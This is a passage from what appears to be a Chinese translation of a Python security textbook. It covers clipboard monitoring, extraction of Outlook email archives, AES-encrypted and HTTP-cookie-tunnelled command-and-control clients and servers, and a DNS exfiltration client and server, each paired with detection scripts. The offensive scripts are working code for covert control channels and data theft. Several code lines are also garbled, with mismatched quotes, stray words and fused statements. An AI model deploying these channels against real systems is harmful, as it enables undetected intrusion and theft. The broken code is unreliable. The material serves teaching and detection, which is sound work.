防范系统剪贴板的滥用很困难，因为剪贴板的设计目的是让计算机上运行的所有应用程序都能读取和写入。检测应用程序通过从剪贴板读取来窃取敏感信息是不可行的。

#### MonitorClipboard.py

```python
import win32gui, win32api, ctypes
from win32clipboard import GetClipboardOwner
from win32process import GetWindowThreadProcessId
from psutil import Process

allowlist = []

def processEvent(hwnd,msg,wparam,lparam):
    if msg == 0x031D:
        try:
            win = GetClipboardOwner()
            pid = GetWindowThreadProcessId(win)[1]
            p = Process(pid)
            name = p.name()
            if name not in allowlist:
                print("Clipboard modified by %s" % name)
        except:
            print("Clipboard modified by unknown process")

def createWindow():
    wc = win32gui.WNDCLASS()
    wc.lpfnWndProc = processEvent
    wc.lpszClassName = 'clipboardListener'
    wc.hInstance = win32api.GetModuleHandle(None)
    class_atom = win32gui.RegisterClass(wc)
    return win32gui.CreateWindow(class_atom, 'clipboardListener', 0, 0, 0, 0, 0, 0,
```


 
电子邮件对于在目标环境中收集情报的攻击者来说可能是一座宝库。电子邮件账户通常包含敏感信息，并提供对用户通信的深入了解，这些信息可以为鱼叉式网络钓鱼攻击提供依据。

虽然现在许多人使用网络邮件服务，但桌面电子邮件应用程序仍然很常见。这些电子邮件客户端通常会缓存电子邮件数据以供离线使用，这使得能够访问目标系统的攻击者可以获取这些数据。

## 收集本地电子邮件数据

Microsoft Outlook 是一种广泛使用的电子邮件客户端。该软件使用两种相关的文件格式来缓存电子邮件数据：

- **Outlook 数据文件（PST）：**用于存储电子邮件备份
- **脱机 Outlook 数据文件（OST）：**用于提供对电子邮件的离线访问

能够访问这些本地电子邮件缓存的攻击者可以搜索其中的内容，以获取敏感和有价值的信息。

### `LocalEmailFiles.py`

```python
from libratom.lib.pff import PffArchive

filename = "sample.pst"

archive = PffArchive(filename)

for folder in archive.folders():
    if folder.get_number_of_sub_messages() != 0:
        for message in folder.sub_messages:
            print("Sender: %s" % message.get_sender_name())
            print("Subject: %s" % message.get_subject())
            print("Message: %s" % message.get_plain_text_body())
```

代码示例 `LocalEmailFiles.py` 旨在提取和分析 Outlook PST 文件的内容。Outlook 文件通常位于 `C:\Users\<username>\Documents\Outlook Files`。

### 访问本地电子邮件缓存

Outlook 的 OST 和 PST 文件格式由 Microsoft 记录。虽然可以编写解析器来读取它们，但 Python 的 `libratom` 模块提供了一个。安装 `libratom` 需要安装 Microsoft Visual C++ 构建工具，如 `libratom` 文档中所述（[`github.com/libratom/libratom#windows-environment-setup`](https://github.com/libratom/libratom#windows-environment-setup)）。

在 `PFFArchive` 实例中打开 PST 或 OST 文件后，可以轻松搜索其内容。`folders` 函数为存档中的文件夹创建迭代器，对于每个文件夹，可以使用 `sub_messages` 迭代其内容。

`LocalEmailFiles` 使用 `libratom` 从存档中的每封电子邮件中提取以下字段：

- 发件人姓名
- 主题
- 纯文本正文

这些提供了消息的高级概述，并能够确定其是否包含感兴趣的数据。`PFFArchive` 还提供了提取消息的 HTML 正文、附件和其他字段的能力。

### 运行代码

由于此代码旨在从 PST 文件中提取数据，因此在系统上有一个 PST 文件会很有帮助。文件 `sample.pst` 提供了一个简单的示例。

在将 `filename` 设置为指向 PST 后，运行代码应该会产生类似于以下的结果：

```
>python LocalEmailFiles.py

Sender: Howard Poston
Subject: Test
Message: b'This is a test\r\n'
```

如图所示，此电子邮件存档包含一封测试电子邮件。但是，其他 PST 可能包含攻击者感兴趣的数据。

## 防范电子邮件收集

本地电子邮件缓存是某些电子邮件客户端工作方式的组成部分。例如，Outlook 创建 OST 文件以避免需要不断从服务器获取电子邮件，并提供对消息的离线访问。

这使得防范这些电子邮件文件中包含的数据的恶意收集变得困难。管理风险的一种方法是确保系统上不存在未知的电子邮件存档。

### `FindEmailArchives.py`

```python
import glob, os
from zipfile import ZipFile
from sys import platform

def findFiles(extensions):
    files = []
    for ext in extensions:
        if platform == "win32":
            pattern = r"~\**\*."+ext
        else:
            pattern = r"~/**/*."+ext
        pattern = os.path.expanduser(pattern)
        f = glob.glob(pattern,recursive=True)
        if ext in archiveFiles:
            for a in f:
                if searchArchiveFile(a):
                    files.append(a)
        else:
            files += f
    return files

archiveFiles = ["zip"]

def searchArchiveFile(filename):
    try:
        for file in ZipFile(filename,"r").namelist():
            email = True in [file.endswith(ext) for ext in emailFiles]
            if email:
                return True
    except:
        return False
    return False

emailFiles = ["pst","ost"]
extensions = emailFiles+archiveFiles

print(findFiles(extensions))
```

代码示例 `FindEmailArchives.py` 旨在实现这一点。它查找以 Outlook 电子邮件存档扩展名（`.pst` 和 `.ost`）结尾的文件，以及可能包含这些文件的存档文件（如 ZIP 文件）。

### 识别电子邮件缓存

在早期的章节中，我们使用 `os.walk` 在文件系统中搜索符合某些标准的文件。但是，这不是唯一的选择。此代码示例使用 Python 的 `glob` 库来查找符合特定模式的文件。

`glob` 模块旨在使用与 Unix shell 相同的规则执行路径扩展；但是，它在 Windows 系统上也能工作。像 `C:\**\*.txt` 这样的模式将在 Windows 系统的 `C:\` 驱动器上匹配任何 `.txt` 文件（如果在 `glob` 中启用了递归）。`\**\` 匹配任何目录列表，而 `*.txt` 匹配文件名。

调用 `glob.glob(pattern,recursive=True)` 将搜索符合指定模式的任何文件，并返回其完整路径。在这种情况下，`findFiles` 函数使用路径扩展将 `~` 转换为 `C:\Users\<username>` 或 `/home/<username>/`（取决于操作系统），并在用户的主目录中搜索电子邮件存档。对模式进行轻微修改将允许搜索整个系统，但可能需要更长的时间。

### 搜索存档文件

使用 `glob.glob` 可以轻松找到未压缩的 PST 和 OST 文件，但这些文件也可能包含在存档文件中。`searchArchiveFile` 函数还搜索 ZIP 存档的内容以查找这些文件。

Python 的 `zipfile` 库可以使用 `namelist` 函数查看 ZIP 存档的内容。然后可以搜索生成的文件列表，以查看它们是否以 `.ost` 或 `.pst` 结尾。

 longing 代码 `[file.endswith(ext) for ext in emailFiles]` 根据文件是否以 `extensions` 中的每个扩展名结尾生成一个 `True` 和 `False` 的列表。通过询问列表中是否存在 `True`，代码确定文件名是否以这些扩展名中的任何一个结尾。如果 ZIP 存档中的任何文件是 OST 或 PST 文件，则该存档将包含在包含电子邮件存档的函数列表中。

### 运行代码

与前面的示例一样，如果用户账户包含 OST 或 PST 文件，则此代码效果最佳。如果是这样，请创建该文件的 ZIP 存档，并将其存储在用户主目录中的某个位置。

使用 `python FindEmailArchives.py` 运行代码应该会产生类似于以下的结果：

```
>python FindEmailArchives.py

Email archives:
C:\Users\hepos\Documents\Outlook Files\user@domain.com.pst
C:\Users\hepos\Documents\Outlook Files\Outlook.pst
C:\Users\hepos\Documents\Outlook Files\user@domain.com.zip
```

如图所示，代码在系统上找到了两个 PST 文件以及从第一个 PST 创建的 ZIP 存档。

识别系统上 Outlook 电子邮件存档的存在并不能保护它们免受攻击者的滥用。但是，它可以帮助确保备份文件不会被忽视，并意外放置在使它们面临风险的位置。

## 总结

对目标系统的访问可以提供对其包含的大量数据的访问。本章探讨了如何将 Python 应用于情报收集任务。


 
本章前半部分讨论了系统剪贴板，如何使用 Python 访问和修改其数据，以及防范这些威胁的挑战。本章后半部分讨论了本地电子邮件缓存（如 Microsoft Outlook 创建的缓存），以及如何使用 Python 从这些文件中查找和提取数据。

## 建议练习

1. `ModifyClipboard` 会在系统剪贴板中查找电子邮件地址，并将其替换为攻击者的电子邮件地址。修改代码，使其查找特定域名的 Oaks 电子邮件，并将其替换为相似的地址。

2. 修改 `ModifyClipboard` 的代码，使其在剪贴板上查找并替换不同类型的数据。

3. 编辑 `MonitorClipboard`，当剪贴板被可疑进程修改时，提取并打印剪贴板的当前内容。

4. `LocalEmailFiles` 不会递归搜索 PST 文件中的子文件夹。修改代码以实现此功能。

5. 编辑 `LocalEmailFiles`，使其像 `FindEmailArchives` 一样在文件系统上查找电子邮件存档，而不是搜索用户指定的文件。

6. 目前，`FindEmailArchives` 仅支持 ZIP 存档。更新代码以同时支持 TAR 文件。

---

# 第 11 章

## 实现命令与控制

渗透测试活动的主要目标之一是让测试人员在目标系统上获得立足点。然而，测试人员位于网络外部，需要一种方式与其内部的恶意软件和其他工具进行通信。

命令与控制通道通过网络提供这些远程管理功能。MITRE ATT&CK 框架的命令与控制战术有 16 种技术用于构建和隐藏此通道，如图 11.1 所示。

如果防御者能够读取命令与控制数据，就更容易检测和清除攻击者在目标环境中的立足点。防范此问题的两种方法是使命令与控制数据不可读，以及使其难以被发现。本章通过 MITRE ATT&CK 的加密通道和协议隧道技术来探讨这两种方法。

本章的代码示例存档可在 `https://www.wiley.com/go/pythonforcybersecurity` 中找到，包含以下示例代码文件：

- `EncryptedChannelClient.py`
- `EncryptedChannelServer.py`
- `DetectEncryptedTraffic.py`
- `ProtocolTunnelingClient.py`
- `ProtocolTunnelingServer.py`
- `ProtocolDecoder.py`

## 加密通道

加密是保护敏感数据免受窃听的最有效方法。使用强加密算法加密的数据，任何没有访问必要密钥的人都无法读取。

虽然这是保护数据免受攻击者侵害的优势，但加密也可以成为攻击者的宝贵工具。命令与控制通信包含敏感数据，可能使防御者更容易确定入侵范围并从其系统中消除它。通过加密命令与控制流量，攻击者使这一目标更难实现。

### 通过加密通道进行命令与控制

任何命令与控制通道都需要客户端和服务器，它们知道如何正确访问和解析发送给它们的数据，并发送响应。

在这种情况下，通信双方都需要知道服务器 IP 和端口、在哪里查找加密数据、使用的加密算法，以及用于加密的密钥。

对于本练习，我们将使用以下选项：

- **服务器 IP：** `Localhost`
- **服务器端口：** `1337`
- **数据位置：** TCP 数据包的有效载荷中
- **加密算法：** 密码块链接（`CBC`）模式下的高级加密标准（`AES`）
- **加密密钥：** 十六字节密钥

掌握这些信息后，我们可以建立一个加密的命令与控制通道。

#### 加密通道客户端

加密通道客户端将嵌入恶意软件中，使其能够与攻击者控制下的服务器通信。客户端发起加密连接，因为服务器不太可能知道将流量发送到哪里（IP、端口等），而且许多防火墙会阻止入站连接。

**`EncryptedChannelClient.py`**

```python
import socket, os
from Crypto.Cipher import AES

host = "127.0.0.1"
port = 1337
key = b"Sixteen byte key"

def encrypt(data,key,iv):
    # Pad data as needed
    data += " "*(16 - len(data) % 16)
    cipher = AES.new(key,AES.MODE_CBC,iv)
    return cipher.encrypt(bytes(data,"utf-8"))

message = "Hello"

with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
    s.connect((host,port))
    iv = os.urandom(16)
    s.send(iv)
    s.send(bytes([len(message)]))
    encrypted = encrypt(message,key,iv)
    print("Sending %s" % encrypted.hex())
    s.sendall(encrypted)
```

代码示例 `EncryptedChannelClient.py` 使用 Python 的 `socket` 库在端口 `1337` 上发送消息。通过使用 `with socket.socket(...) as s` 代码模式，代码将在完成后自动关闭套接字。创建套接字实例 `s` 后，使用 `connect` 命令设置该套接字以向特定服务器 IP 和端口发送消息。

`AES` 是一种分组密码，意味着它以固定大小的块（128 位）加密和解密数据。要允许多个块的加密，需要分组密码的工作模式，例如 `CBC` 模式。

`CBC` 模式需要一个 16 字节的初始化向量（`IV`）。此值对于每次通信必须是唯一的，且不是秘密值。`EncryptedChannelClient` 使用 Python 的 `os.urandom` 生成此值，然后通过套接字发送出去。

接下来，代码发送加密数据的长度。如前所述，`AES` 加密固定大小的块，这意味着长度不是 128 位精确倍数的明文必须填充到长度。在通道中发送加密数据的长度使得服务器可以去除此填充。

最后，代码使用 `encrypt` 函数在发送前加密消息。此函数用空格字符将消息填充到所需长度，在 `cipher` 中初始化 `AES` 的新实例，然后调用 `cipher.encrypt` 加密数据。主函数中的 `sendall` 命令随后通过套接字将此数据发送到服务器。

#### 加密通道服务器

连接的服务器端必须能够逆转客户端执行的每个操作。服务器将接收三段数据：

- 初始化向量
- 消息长度
- 加密消息

服务器必须能够使用预共享密钥解密消息，然后使用提供的消息长度去除消息中的填充。

**`EncryptedChannelServer.py`**

```python
import socket
from Crypto.Cipher import AES

host = "127.0.0.1"
port = 1337
key = b"Sixteen byte key"

def decrypt(data,key,iv):
    cipher = AES.new(key,AES.MODE_CBC,iv)
    return cipher.decrypt(data)

with socket.socket(socket.AF_INET,socket.SOCK_STREAM) as s:
    s.bind((host,port))
    s.listen()
    conn,addr = s.accept()
    with conn:
        iv = conn.recv(16)
        length = conn.recv(1) # Assumes short messages
        data = conn.recv(1024)
        while True:
            d = conn.recv(1024)
            if not d:
                break
            data += d
       irenplaintext = decrypt(data,key,iv).decode("utf-8")[:ord(length)]
        print("Received: %s"% plaintext)
```


 
代码示例 `EncryptedChannelServer.py` 实现了这一功能。与客户端代码类似，它使用 Python 的 `socket` 库来访问端口。不过，它使用 `bind` 和 `listen` 命令来监听端口，而不是像客户端那样尝试连接到远程端口。开始监听后，它使用 `accept` 命令来接收连接上的数据。

服务器确切知道客户端将发送什么内容，并从通道中分三个块读取数据：

- 一个 16 字节的 IV
- 一个 1 字节的消息长度
- 一个可变长度的密文

一旦从通道中读取完所有数据（由 `d` 为 `None` 表示），密文就被发送到 `decrypt` 函数，该函数创建一个 AES 实例并调用 `decrypt` 来检索明文。

在将消息输出到终端之前，`main` 函数使用命令 `[:ord(length)]` 来去除填充。`ord` 函数将字符转换为整数，从而能够定义发送消息的长度。

### 运行代码

客户端代码设计为使用 `socket` 库连接到远程端口。

如果此端口上没有应用程序在监听，连接将被拒绝，代码将失败。因此，客户端启动时服务器需要正在运行。

在一个终端窗口中启动服务器代码。然后，在第二个窗口中运行客户端代码。

两个终端窗口都应该输出一些内容。服务器窗口应显示以下内容：

```
>python EncryptedChannelServer.py
Received: Hello
```

这是客户端发送的消息。客户端代码应产生类似以下的输出：

```
>EncryptedChannelClient.py
Sending 26a4f2355dc86825ec129c70a66941f8
```

在这里，我们看到一个十六进制编码的值被发送到服务器。在此打印消息中需要某种形式的编码，因为密文通常包含不可打印的字符。但是，服务器接收的是原始字节，而不是编码后的数据。

这两个 Python 脚本在客户端和服务器之间实现了一个加密的命令与控制通道。然而，在此代码中使用 AES——一种对称加密算法——并不是一个好的选择。AES 使用相同的密钥进行加密和解密，这意味着对客户端代码（位于目标系统上）的分析会暴露加密密钥，并允许解密命令与控制流量。

更好的选择是非对称加密算法，它使用公钥进行加密，使用私钥进行解密。虽然客户端的私钥可能通过恶意软件分析而暴露，从而允许解密从服务器到客户端的消息，但发送到服务器的任何数据都会受到服务器私钥的保护。

## 检测加密 C2 通道

上一节中的代码部分使用 AES 在客户端和服务器之间建立了加密通道。即使防御者识别出命令与控制流量，他们也无法在没有解密密钥的情况下读取它。

然而，知道加密命令与控制通道的存在可以帮助防御者识别系统上是否存在恶意软件。如果恶意软件使用嵌入在恶意软件中的密钥进行对称加密，那么流量解密可能是可行的。

### DetectEncryptedTraffic.py

```python
from scapy.all import *
from pandas import Series
from scipy.stats import entropy

def calcEntropy(data):
    b = bytearray(data)
    s = Series(b)
    counts = s.value_counts()
    return entropy(counts)

entropyThreshold = 2.5

def processPayloads(p):
    if not p.haslayer(Raw):
        return
    load = p[Raw].load
    e = calcEntropy(load)
    if e >= entropyThreshold and len(load) % 16 == 0:
        print("Potentially encrypted data detected with entropy %f" % e)
        print("\t%s" % load.hex())
    return

sniff(offline="EncryptedChannel.pcapng", prn=processPayloads)
```

代码示例 `DetectEncryptedTraffic.py` 旨在识别系统上的加密命令与控制流量。通过计算流量的熵并将其与阈值进行比较，该脚本可以识别可能是加密的数据。

### 执行熵计算

熵是衡量数据样本中包含的随机性的指标。对于真正随机的数据，一个字节具有特定值的概率是 1/256。对于结构化数据，例如英文文本，某些字节的概率远高于其他字节。

熵计算测量某些值被观察到出现的速率与其预期概率之间的偏差。由于加密数据本质上是随机的，而未加密数据则不是，因此熵可用于识别网络流量中可能是加密的数据。

`calcEntropy` 函数使用 `pandas` 和 `scipy` 库来计算字节数组的熵。`pandas` 库的 `Series` 类包含一个 `value_counts` 函数，用于计算序列中每个值的出现次数。这可用于计算每个潜在字节值（0–255）的出现次数。

在 `scipy.stats` 中，`entropy` 函数将获取这些值计数并计算观测数据的熵。熵越高，数据越随机。

### 检测加密流量

有了计算熵的能力，我们可以测试网络流量携带的数据是否看起来随机。由于前面的代码示例将加密数据嵌入到 TCP 数据包的有效载荷中，我们提取相同的有效载荷并计算其熵。

`processPayloads` 函数有两个标准来确定数据包的有效载荷是否可能是加密的：

- 数据的熵超过给定阈值。
- 数据的长度是 16 字节的倍数。

第二个标准利用了 AES 是一种分组密码的事实。AES 以 16 字节的块加密数据，因此任何具有不同块长度的数据都不可能是 AES 密文。虽然这是 AES 特有的，但它可以帮助区分 AES 加密数据和其他随机数据。

### 运行代码

Wireshark 数据包捕获文件 `EncryptedChannel.pcapng` 包含运行 `EncryptedChannelClient` 和 `EncryptedChannelServer` 时的流量捕获。

`DetectEncryptedChannel` 目前使用 `sniff` 离线处理此文件。运行代码应产生以下结果：

```
>python DetectEncryptedTraffic.py
Potentially encrypted data detected with entropy 2.685945
	7ee8fededb24178bb01a02a65622c9db
Potentially encrypted data detected with entropy 2.599302
	ab74717a194d54b9f8cb3e6262b71519
```

如图所示，分析流量捕获识别出两块可能是加密的数据。在这两种情况下，计算的熵都相对较高（超过 2.5）。这结合数据的长度（两种情况下都是 16 字节），表明它可能是加密的。

虽然此代码能够识别加密流量，但大多数互联网流量都是加密的，这会产生大量的误报检测。此技术应与其他分析结合使用，例如查找通常不连接到网络的进程的网络流量。

## 协议隧道

数据加密通过使命令与控制流量对防御者不可读来防止窃听。另一种方法是隐藏流量，使攻击者难以首先检测到它。

这就是协议隧道采用的方法。命令与控制流量隐藏在另一种协议的流量中。要分析命令与控制流量，防御者需要识别其存在并确定如何提取和处理嵌入的流量。

### 通过协议隧道进行命令与控制


 
协议隧道的设计目的是将命令与控制数据偷偷绕过网络防御。为此，它必须使用一种网络协议，该协议既能被允许通过企业防火墙，又足够常见，不会引起怀疑。

HTTP(S)协议同时满足这两个标准，而且还提供了充足的空间，可以将数据隐藏在看似合法的流量中。HTTP 请求包含大量可选请求头，可用于在 HTTP 流量中携带命令与控制数据。HTTP 响应是网页，同样提供了充足的空间来嵌入数据或其他恶意内容。

### 协议隧道客户端

HTTP 协议有多个可选请求头。已知某些恶意软件变种（如 CozyCar）会使用 HTTP 请求头来携带命令与控制数据。

CozyCar（`https://attack.mitre.org/software/S0046/`）——以及许多网站——使用 HTTP `Cookie`字段来携带敏感数据。该字段原本用于携带用户认证信息（通常是加密和编码后的），因此在该字段中看到随机的编码数据并不会引起怀疑。

#### ProtocolTunnelingClient.py

```python
import requests

from base64 import b64encode,b64decode

def C2(url,data):

    response = requests.get(url,headers={'Cookie': b64encode(data)})    print(b64decode(response.content))

url = "http://127.0.0.1:8443"

data = bytes("C2 data","utf-8")

C2(url,data)
```

所示的`ProtocolTunnelingClient.py`代码示例旨在使用`Cookie`字段进行协议隧道。`Cookie`字段包含使用 Base64 编码的数据。

Python 的`requests`库可以轻松生成 HTTP 请求并解析响应。该库的`get`函数向特定 URL 发起 HTTP GET 请求，HTTP 请求头可以通过向`headers`变量传递一个 Python 名称-值对字典来定义。

`get`函数返回服务器发送的响应。在本例中，HTTP 服务器将 Base64 编码的数据嵌入 HTTP 响应体中。

### 协议隧道服务器

协议隧道服务器需要接收并处理客户端发送的常规数据，然后发送响应。在本例中，它需要访问并解码 HTTP cookie 中包含的数据，并在 HTTP 响应体中发送编码后的响应。

#### ProtocolTunnelingServer.py

```python
from http.server import BaseHTTPRequestHandler, HTTPServer
from base64 import b64decode,b64encode

class C2Server(BaseHTTPRequestHandler):

    def do_GET(self):

        # Parse headers
        data = b64decode(self.headers["Cookie"]).decode("utf-8").rstrip()

        print("Received: %s"%data)

        if data == "C2 data":

            response = b64encode(bytes("Received","utf-8"))

            self.send_response(200)
            self.end_headers()
            self.wfile.write(response)

        else:

            self.send_error(404)

if __name__ == "__main__":

    hostname = ""
    port = 8443

    webServer = HTTPServer((hostname,port),C2Server)

    try:
        webServer.serve_forever()
    except KeyboardInterrupt:
        pass

    webServer.server_close()
```

`ProtocolTunnelingServer.py`代码示例实现了连接的**服务器端**。虽然这段代码比客户端更复杂，但它利用 Python 库实现了一个功能完整的 HTTP 服务器。

`http.server`库使得用几行代码就能创建 HTTP 服务器成为可能。主要要求是创建一个服务器类，定义服务器在收到不同类型请求时应该执行的操作。

在本例中，协议隧道客户端设计使用 HTTP GET 请求发送命令与控制流量。为了处理这些请求，HTTP 服务器必须定义一个`do_GET`函数。

在`C2Server`的`do_GET`函数中，可以使用`self`变量访问 HTTP 请求的各个组成部分。在`self.headers`中访问与键`Cookie`关联的值，即可获取客户端发送的 Base64 编码值。然后，服务器可以对该值进行解码和处理。

该服务器旨在保护自己免受可能发送请求以查看服务器响应的安全研究人员分析。如果命令与控制请求不符合某些条件（在本例中包含短语`C2 data`），服务器将返回`404`错误，而不是其正常响应。

有效请求将收到`200`响应，表示请求成功。该响应的内容包括来自服务器的 Base64 编码确认。

### 运行代码

客户端和服务器代码目前设置为在同一系统上运行，`url`的值设置为回环地址。首先，在单独的终端中启动服务器，然后启动客户端。

客户端和服务器都会相互发送消息。服务器窗口应显示以下输出：

```
>python ProtocolTunnelingServer.py

Received: C2 data
127.0.0.1 - - [15/Sep/2021 18:31:15] "GET / HTTP/1.1" 200 -
```

这两行输出包括服务器从客户端接收到的数据（`C2 data`）以及传递该数据的 HTTP 请求记录。然后服务器发送响应，该响应显示在客户端的输出中。

```
>python ProtocolTunnelingClient.py

b'Received'
```

通过将命令与控制数据嵌入 HTTP 流量中，客户端和服务器使其比像前面的示例那样直接放在 TCP 载荷中更难检测。这使得防御者更难利用命令与控制数据来识别和调查潜在的恶意软件感染。

## 检测协议隧道

协议隧道的目标是向防御者隐藏网络流量。这使得该流量的检测和分析更加困难。

然而，如果了解隧道数据的格式，就有可能找到"看起来正确"的数据。例如，Base64 编码算法在恶意软件命令与控制通信中的使用非常普遍，因为它有助于保护数据不被基于模式匹配的方式检测到。

通过寻找不该出现 Base64 编码数据的地方，就有可能检测到协议隧道。

### ProtocolDecoder.py

```python
from scapy.all import *
from scapy.layers.http import *
from base64 import b64decode

b64regex = b"[A-Za-z0-9+/=]+"

def extractData(data):

    data = data.rstrip()

    matches = re.findall(b64regex,data)

    for match in matches:

        if len(match) == 0:
            continue

        try:

            if not len(match) % 4 == 0:

                padnum = (4-len(match)%4)%4
                match += b"='' * padnum

            decoded = b64decode(match).decode("utf-8")

            if len(decoded) > 5 and decoded.isprintable():

                print("Decoded: %s"%decoded)

        except:
            continue

def extractHTTP(p):

    fields = None

    if p.haslayer(HTTPRequest):

        fields = p[HTTPRequest].fields

    else:

        fields = p[HTTPResponse].fields

    for f in fields:

        data = fields[f]

        if isinstance(data,str):

            extractData(data)

        elif isinstance(data,dict):

            for d in data:
                extractData(data[d])

        elif isinstance(data,list) or isinstance(data,tuple):

            for d in data:
                extractData(d)

def extractRaw(p):

    extractData(p[Raw].load)

def analyzePackets(p):

    if p.haslayer(HTTPRequest) or p.haslayer(HTTPResponse):

        p.show()
        extractHTTP(p)

    elif p.haslayer(Raw):

        extractRaw(p)

sniff(prn=analyzePackets)
```

`ProtocolDecoder.py`代码示例使用这种技术来检测协议隧道。通过在各种数据包字段中搜索 Base64 编码的数据，它可以找到并解码隐藏的命令与控制流量。

### 提取字段数据


 
协议隧道的一个优势在于，合法协议中有许多不同的位置可以隐藏数据。这使得检测协议隧道变得困难，因为潜在的可疑位置实在太多。

`ProtocolDecoder` 旨在检查 HTTP 流量和数据包载荷中的 Base64 编码数据。使用 `scapy`，可以遍历 HTTP 请求或响应的各个字段。然后可以利用 Python 的 `isinstance` 函数来确定字段中数据的类型，从而将其内容提取为字符串。

### 识别编码数据

在 Python 中判断数据是否为 Base64 编码的最佳方法是尝试解码。如果能成功解码，则说明是 Base64 编码；否则，会抛出异常。

然而，某个特定字段中的全部数据并不能保证都是 Base64 编码的。为了避免遗漏编码数据，`extractData` 函数使用了一个匹配 Base64 编码数据的正则表达式，从字段中提取所有匹配项。然后这些匹配项可以使用 Base64 进行解码。

最后一步，`extractData` 函数假设编码数据由可打印文本组成。如果是这样，数据将被打印出来；否则，将作为误报而被拒绝。

### 运行代码

`ProtocolDecoder` 旨在识别由 `ProtocolTunnelingClient` 和 `ProtocolTunnelingServer` 执行的协议隧道。然而，`scapy` 的 `sniff` 函数无法在环回适配器上流动的流量中工作。

这意味着 `ProtocolTunnelingClient` 和 `ProtocolTunnelingServer` 必须在不同的系统上运行（或两个虚拟机），因此需要相应地更新客户端代码中的 IP 地址。在启动它们之前，在其中一台系统上运行 `ProtocolDecoder`。

服务器和客户端代码应产生与上一节相同的输出。`ProtocolDecoder` 的输出应类似于以下内容：

```
>python ProtocolDecoder.py

Decoded: C2 data
Decoded: Received
```

这是协议隧道客户端和服务器发送的两条消息。

`ProtocolDecoder` 脚本成功识别并提取了隐藏在 HTTP 流量中的编码数据。

---

# 第 11 章：实现命令与控制

## 摘要

命令与控制通道使攻击者能够远程与目标环境中的恶意软件进行交互。然而，攻击的成功可能取决于阻止或延迟防御者发现该通道。

本章演示了几种使用 Python 代码创建和检测命令与控制流量的方法。本章前半部分探讨了使用加密来对抗分析，后半部分示例则实现并检测了用于命令与控制的协议隧道。

## 建议练习

1. 修改 `EncryptedChannelClient` 和 `EncryptedChannelServer`，使其使用非对称加密算法（如 RSA）。
2. 重写 `PrototocolTunnelingClient` 和 `ProtocolTunnelingServer`，使其通过不同的网络协议进行隧道传输。
3. 修改 `ProtocolDecoder`，以支持检测这种新协议的协议隧道。

---

# 第 12 章：数据渗出

数据窃取是许多网络攻击活动的主要——如果不是首要——目标。

在前面的章节中，我们讨论了收集大量对攻击者有价值的数据的方法。

然而，能够访问目标网络内部的数据，并不等同于能够在不被检测的情况下将数据传出网络。这是 MITRE ATT&CK 框架中"渗出"战术的重点，如图 12.1 所示。

数据渗出可以通过几种不同的方式发生，这些方式与上一章的命令与控制通道有显著重叠。在本章中，我们将探讨使用 Python 通过替代协议和非应用层协议进行数据渗出的方法。

本章的代码示例存档可在 https://www.wiley.com/go/pythonforcybersecurity 找到，包含以下示例代码文件：

- `DNSExfiltrationClient.py`
- `DNSExfiltrationServer.py`
- `DetectAlternativeProtocol.py`
- `NonApplicationClient.py`
- `NonApplicationServer.py`
- `DetectNonApplicationProtocol.py`

## 替代协议

网络协议的设计目的是服务于不同的用途。有些协议（如 HTTP 和 SMTP）旨在系统之间传输数据，这使它们成为数据渗出的合理选择。其他协议（如 ICMP 和 DNS）则旨在使互联网正常运行，用于传输错误消息或将域名转换为 IP 地址。

然而，虽然 DNS 等协议并非为数据传输而设计，但这并不意味着它们不能用于此目的。通过其中一种替代 exo 替代协议执行数据渗出，可以使攻击者逃避专注于"传统"数据传输协议的工具和防御者的检测。

### 通过替代协议进行数据渗出

DNS 可以成为数据渗出协议，原因有几个。DNS 流量对互联网的正常运行至关重要，因此通常被允许通过企业防火墙。此外，DNS 请求会被路由到由域名所有者选择的 DNS 服务器，确保与攻击者控制的域名相关的请求会发送到攻击者控制的服务器。

数据渗出——以及命令与控制——可以通过在请求或回复中嵌入数据，或在响应中嵌入命令来通过 DNS 执行。DNS 的设计甚至意味着不同的请求可以针对共享同一攻击者控制的 DNS 服务器的不同域名。

#### 替代协议客户端

实现数据渗出系统需要客户端和服务器代码。客户端的作用是以不显眼的方式将渗出数据嵌入到数据包中。

**`DNSExfiltrationClient.py`**

```python
from scapy.all import *
from base64 import b64encode

ip = ""
port = 13337
domain = "google.com'

def process(response):
    if response.haslayer(DNS) and response[DNS].ancount > 0:
        code = str(response[DNS].an.rdata)[-1]
        if int(code) == 1:
            print("Received successfully")
        elif int(code) == 2:
            print("Acknowledged end transmission")
        else:
            print("Transmission error")

def DNSRequest(subdomain):
    global domain
    d = bytes(subdomain + "." + domain,"utf-8")
    query = DNSQR(qname=d)
    p = IP(dst=bytes(ip,"utf-8"))/UDP(dport=port)/DNS(qd=query)
    result = sr1(p,verbose=False)
    process(result)

chunkLength = 12

def sendData(data):
    for i in range(0,len(data),chunkLength):
        chunk = data[i:min(i+chunkLength,len(data))]
        print("Transmitting %s"%chunk)
        encoded = b64encode(bytes(chunk,"utf-8"))
        print(encoded)
        encoded = encoded.decode("utf-8").rstrip("=")
        DNSRequest(encoded)

data = "This is data being exfiltrated over DNS"
sendData(data)
data = "R"
sendData(data)
```

代码示例 `DNSExfiltrationClient.py` 使用 DNS 查询中的主机名进行数据渗出。虽然所有请求都指向相同的基础域名，但它们具有不同的子域名，这些子域名包含渗出的数据。

在本例中，待发送的消息被分成 12 个字符的块，并进行 Base64 编码。然后客户端使用 `scapy` 构建包含每个编码块的 DNS 请求，将其发送出去，并接收来自服务器的响应。然后处理该响应以确定服务器对传输消息的回应。此响应编码在服务器响应中发送的 IP 地址的最后一个八位字节中。


 
该程序的主函数通过通道发送两条消息。第一条包含要发送的数据（这是通过 DNS 外泄的数据）。

第二条消息是字母 `R`，表示外泄已完成。

### 替代协议服务器

在此示例中，客户端使用 DNS 请求向外发送数据，并在响应中接收来自服务器的确认消息。相应的服务器代码需要能够解析 DNS 请求主机名中发送的消息，并发送适当的响应。

#### `DNSExfiltrationServer.py`

```python
from scapy.all import *

import socket

from base64 import b64decode

from time import sleep

port = 13337

def sendResponse(query,ip):

    question = query[DNS].qd

    answer = DNSRR(rrname=question.qname,ttl=1000,rdata=ip)

    ip = IP(src=query[IP].dst,dst=query[IP].src)

    dns = DNS(

        id=query[DNS].id,

        qr=1,

        qdcount=1,

        ancount=1,

        qd=query[DNS].qd,

        an=answer)

    if query.haslayer(UDP):

        udp = UDP(dport=query[UDP].sport,sport=port)

        response = ip/udp/dns

    elif query.haslayer(TCP):

        TCP(dport=query[TCP].sport,sport=port)

        response = ip/tcp/dns

    else:

        return

    send(response,verbose=0)

extracted = ""

def extractData(x):

    global extracted

    if x.haslayer(DNS) and not x.haslayer(ICMP):

